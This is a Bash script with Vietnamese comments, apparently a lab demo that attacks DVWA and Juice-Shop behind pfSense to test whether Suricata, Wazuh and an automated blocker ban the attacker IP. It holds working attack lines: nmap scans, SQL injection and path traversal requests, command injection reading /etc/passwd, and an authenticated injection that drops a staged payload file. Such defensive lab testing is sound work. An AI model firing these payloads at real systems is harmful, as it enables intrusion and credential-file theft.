#!/usr/bin/env bash
set -u

TARGET_WAN="${1:-192.168.63.134}"
DVWA_PORT="${DVWA_PORT:-80}"
JUICE_PORT="${JUICE_PORT:-3000}"
DVWA_USER="${DVWA_USER:-admin}"
DVWA_PASS="${DVWA_PASS:-password}"
STAGING_FILE="${STAGING_FILE:-/opt/lab-staging/linux_payload.bin}"
DROPPED_FILE="${DROPPED_FILE:-/tmp/stage1_linux_payload.bin}"

# Bao ve co ban: chi cho phep chay toi IP Private RFC1918 trong lab
if [[ ! "$TARGET_WAN" =~ ^(192\.168\.|10\.|172\.(1[6-9]|2[0-9]|3[0-1])\.) ]]; then
  echo "[!] Tu choi chay: '$TARGET_WAN' khong phai IP Private RFC1918 trong lab."
  exit 1
fi

echo "============================================================"
echo " MINI-SOC DEMO KIT — KALI WAN ATTACKER"
echo " Muc tieu pfSense WAN : $TARGET_WAN (NAT -> Linux 192.168.214.10)"
echo " DVWA Port            : $DVWA_PORT | Juice-Shop Port : $JUICE_PORT"
echo "============================================================"
echo
read -r -p "[Nhan ENTER de bat dau MAN 1: Quet cong + Tan cong Web DVWA/Juice-Shop] "

echo "[1/3] Nmap quick SYN/TCP scan vao $TARGET_WAN ..."
if [[ "$(id -u)" -eq 0 ]]; then
  nmap -n -sS -Pn -T4 -p "22,$DVWA_PORT,443,$JUICE_PORT,8080" --max-retries 1 "$TARGET_WAN" || true
else
  nmap -n -sT -Pn -T4 -p "22,$DVWA_PORT,443,$JUICE_PORT,8080" --max-retries 1 "$TARGET_WAN" || true
fi

echo
echo "[2/3] Gui song song chuoi HTTP Attack (Nikto UA, SQLi Juice-Shop, Traversal/CMDi DVWA) ..."
(curl -sS -m 2 -o /dev/null -A "Mozilla/5.00 (Nikto/2.1.6)" "http://$TARGET_WAN:$DVWA_PORT/login.php" || true) &
(curl -sS -m 2 -o /dev/null -A "sqlmap/1.7" "http://$TARGET_WAN:$JUICE_PORT/rest/products/search?q=%27%20OR%201%3D1--" || true) &
(curl -sS -m 2 -o /dev/null "http://$TARGET_WAN:$DVWA_PORT/vulnerabilities/fi/?page=../../../../etc/passwd" || true) &
(curl -sS -m 2 -o /dev/null "http://$TARGET_WAN:$DVWA_PORT/?cmd=id%3Bcat%20/etc/passwd" || true) &
wait

echo
echo "[3/3] Thu dang nhap DVWA va kich hoat Command Injection tha tinh mau Linux (ELF/PHP Webshell, khong chay) tu $STAGING_FILE ..."
COOKIE_JAR="$(mktemp)"
trap 'rm -f "$COOKIE_JAR"' EXIT

LOGIN_HTML="$(curl -sS -m 5 -c "$COOKIE_JAR" -b "$COOKIE_JAR" "http://$TARGET_WAN:$DVWA_PORT/login.php" || true)"
USER_TOKEN="$(printf '%s' "$LOGIN_HTML" | sed -n "s/.*name=['\"]user_token['\"] value=['\"]\([^'\"]*\)['\"].*/\1/p" | head -n 1)"

DVWA_DROP_OK=0
if [[ -n "$USER_TOKEN" ]]; then
  curl -sS -L -m 5 -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    -d "username=$DVWA_USER&password=$DVWA_PASS&Login=Login&user_token=$USER_TOKEN" \
    "http://$TARGET_WAN:$DVWA_PORT/login.php" > /dev/null || true

  # Dat cookie security=low va gui payload Command Injection (chi copy file tinh, khong thuc thi)
  EXEC_RESP="$(curl -sS -m 5 -b "$COOKIE_JAR" -b "security=low" \
    --data-urlencode "ip=127.0.0.1; cp $STAGING_FILE $DROPPED_FILE && ls -la $DROPPED_FILE" \
    --data-urlencode "Submit=Submit" \
    "http://$TARGET_WAN:$DVWA_PORT/vulnerabilities/exec/" || true)"

  if printf '%s' "$EXEC_RESP" | grep -q "$DROPPED_FILE"; then
    DVWA_DROP_OK=1
    echo "[+] DVWA Command Injection da tha tinh $DROPPED_FILE thanh cong!"
  fi
fi

if [[ "$DVWA_DROP_OK" -eq 0 ]]; then
  echo "[!] Khong tu dong khai thac duoc qua form DVWA (co the DVWA chua init DB hoac khac auth)."
  echo "    -> Hay chạy ngay lenh du phong nay tren terminal Victim Linux (trong 10s sau Man 1):"
  echo "       cp $STAGING_FILE $DROPPED_FILE"
fi

echo
echo "============================================================"
echo " Cho ~15-20 giay de Suricata -> Wazuh -> AI -> pfSense khoa IP."
read -r -p "[Nhan ENTER de kiem chung tu Kali sau khi pfSense da chan] "
echo "============================================================"

echo "[*] Thu ket noi lai DVWA ($TARGET_WAN:$DVWA_PORT) — ky vong bi Timeout / Blocked:"
if curl -I -m 4 "http://$TARGET_WAN:$DVWA_PORT/"; then
  echo "[!] Van ket noi duoc — cho them vai giay hoac kiem tra Live Stream Web GUI."
else
  echo "[+] KET NOI BI CHAN (pfSense SOC_BLOCKLIST da co hieu luc)!"
fi

echo "[*] Thu ket noi lai Juice-Shop ($TARGET_WAN:$JUICE_PORT):"
if curl -I -m 4 "http://$TARGET_WAN:$JUICE_PORT/"; then
  echo "[!] Van ket noi duoc — kiem tra lai rule/alias tren pfSense."
else
  echo "[+] KET NOI JUICE-SHOP CUNG BI CHAN THANH CONG!"
fi
